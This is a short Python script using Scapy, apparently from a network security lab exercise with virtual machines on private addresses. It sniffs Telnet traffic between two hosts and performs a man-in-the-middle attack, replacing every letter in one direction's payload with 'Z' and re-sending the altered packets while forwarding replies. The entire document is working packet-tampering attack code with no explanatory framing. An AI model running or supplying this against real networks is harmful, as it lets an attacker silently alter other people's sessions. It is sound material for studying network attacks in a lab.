#!/usr/bin/python3
from scapy.all import *

VM02_IP = "172.16.0.3"
VM03_IP = "172.16.0.2"

def spoof_pkt(pkt):
    if not (IP in pkt and TCP in pkt):
        return
    if not pkt[TCP].payload:
        return

    if pkt[IP].src == VM02_IP and pkt[IP].dst == VM03_IP:
        data = pkt[TCP].payload.load
        print("*** %s, length: %d" % (data, len(data)))

        newpkt = pkt[IP]
        del(newpkt.chksum)
        del(newpkt[TCP].payload)
        del(newpkt[TCP].chksum)

        data_list = list(data)

        for c in range(0, len(data_list)):
            if chr(data_list[c]).isalpha():
                data_list[c] = ord('Z')

        newdata = bytes(data_list)
        send(newpkt/newdata)

    elif pkt[IP].src == VM03_IP and pkt[IP].dst == VM02_IP:
        send(pkt[IP], verbose=0)

sniff(filter="tcp port 23 and not host 172.16.0.4", prn=spoof_pkt)

